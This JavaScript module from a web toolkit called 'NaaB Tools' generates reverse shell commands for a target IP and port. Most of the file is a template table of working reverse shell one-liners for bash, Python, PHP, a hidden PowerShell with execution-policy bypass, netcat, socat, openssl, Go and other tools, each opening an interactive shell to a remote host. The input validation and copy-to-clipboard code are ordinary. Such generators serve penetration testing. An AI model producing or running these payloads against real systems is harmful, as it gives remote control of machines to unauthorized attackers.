/**
 * NaaB Tools — Reverse Shell Generator Tool Module
 */import { $, toast, copyText, isIPv4, isIPv6, isDomain } from '../core/utils.js';

export function initRevshellTool() {
  const rsGenBtn = $('rsGen');
  if (!rsGenBtn) return;

  const rsTemplates = {
    bash: (ip, p) => `bash -i >& /dev/tcp/${ip}/${p} 0>&1`,
    python: (ip, p) => `python -c 'import socket,subprocess,os;af=socket.AF_INET6 if ":" in "${ip}" else socket.AF_INET;s=socket.socket(af,socket.SOCK_STREAM);s.connect(("${ip}",${p},0,0) if af==socket.AF_INET6 else ("${ip}",${p}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
    php: (ip, p) => `php -r '$sock=fsockopen("${ip.includes(':') ? `[${ip}]` : ip}",${p});exec("/bin/sh -i <&3 >&3 2>&3");'`,
    powershell: (ip, p) => `powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$client = New-Object System.Net.Sockets.TCPClient('${ip}',${p});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`,
    netcat: (ip, p) => ip.includes(':') ? `nc -6 -e /bin/sh ${ip} ${p}\n# Alt (no -e): rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc -6 ${ip} ${p} >/tmp/f` : `nc -e /bin/sh ${ip} ${p}\n# Alt (no -e): rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${ip} ${p} >/tmp/f`,
    ruby: (ip, p) => `ruby -rsocket -e 'exit if fork;c=TCPSocket.new("${ip}","${p}");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read} end'`,
    perl: (ip, p) => `perl -e 'use Socket;$i="${ip}";$p=${p};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
    nodejs: (ip, p) => `require('child_process').exec('bash -i >& /dev/tcp/${ip}/${p} 0>&1')`,
    java: (ip, p) => `java -rsc 'import java.io.*;import java.net.*;public class R{public static void main(String[] a)throws Exception{Socket s=new Socket("${ip}",${p});Process p=Runtime.getRuntime().exec("/bin/sh -i");new Thread(()->{try{var is=s.getInputStream();var os=s.getOutputStream();var pi=p.getInputStream();var po=p.getOutputStream();int c;while((c=is.read())>=0)po.write(c);po.flush();}catch(Exception e){}}).start();int c;while((c=pi.read())>=0)os.write(c);os.flush();}}' R`,
    lua: (ip, p) => `lua -e 'require("socket");require("os");local s=socket.tcp();s:connect("${ip}",${p});local t={client=s};local f=loadstring("local t=...;while true do local x,i,j=t.client:receive();if x==nil then break end;local p=io.popen(x);local o=p:read(\"*a\");t.client:send(o);end");f(t)'`,
    socat: (ip, p) => `socat ${ip.includes(':') ? `TCP6:[${ip}]:${p}` : `TCP:${ip}:${p}`} EXEC:'bash -li',pty,stderr,setsid,sigint,sane`,
    busybox: (ip, p) => `busybox nc ${ip} ${p} -e /bin/sh`,
    openssl: (ip, p) => `# On attacker: openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes\n#   openssl s_server -quiet -key key.pem -cert cert.pem -port ${p}\n# On target:\nopenssl s_client -quiet -connect ${ip.includes(':') ? `[${ip}]:${p}` : `${ip}:${p}`} | /bin/bash 2>&1 | openssl s_client -quiet -connect ${ip.includes(':') ? `[${ip}]:${p}` : `${ip}:${p}`}`,
    golang: (ip, p) => `echo 'package main;import("os/exec";"net");func main(){c,_:=net.Dial("tcp","${ip.includes(':') ? `[${ip}]:${p}` : `${ip}:${p}`}");cmd:=exec.Command("/bin/sh","-i");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/r.go && go run /tmp/r.go`,
    zsh: (ip, p) => `zsh -c 'exec 0<>/dev/tcp/${ip}/${p} && exec 1>&0 && exec 2>&0 && /bin/sh -i'`,
    mkfifo: (ip, p) => `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ${ip.includes(':') ? `-6 ${ip}` : ip} ${p} >/tmp/f`,
  };

  function isValidTarget(v) {
    if (!v || /\s/.test(v)) return false;
    return isIPv4(v) || isIPv6(v) || isDomain(v);
  }

  function validPort(v) {
    const n = parseInt(v, 10);
    return Number.isFinite(n) && n > 0 && n <= 65535 && String(n) === v;
  }

  rsGenBtn.addEventListener('click', () => {
    const lang = $('rsLang').value;
    const ip = $('rsIp').value.trim() || '10.0.0.1';
    const port = $('rsPort').value.trim() || '4444';
    if (!isValidTarget(ip)) {
      $('rsOutput').textContent = 'Error: Invalid target. Use a valid IPv4 (10.0.0.1), IPv6 (::1), or hostname (attacker.example.com).';
      return;
    }
    if (!validPort(port)) {
      $('rsOutput').textContent = 'Error: Invalid port. Must be 1-65535.';
      return;
    }
    const tpl = rsTemplates[lang];
    if (typeof tpl !== 'function') {
      $('rsOutput').textContent = 'Error: Unknown language selected.';
      return;
    }
    $('rsOutput').textContent = tpl(ip, port);
    $('rsOutput').classList.remove('empty');
  });

  if ($('rsCopy')) {
    $('rsCopy').addEventListener('click', async () => {
      const v = $('rsOutput').textContent;
      if (!v || $('rsOutput').classList.contains('empty')) {
        toast('Nothing to copy — click Generate first');
        return;
      }
      const ok = await copyText(v);
      toast(ok ? 'Copied!' : 'Copy failed');
    });
  }

  // NOTE: intentionally no auto-generate on load — output appears only
  // after the user picks a language/target and clicks Generate.
}
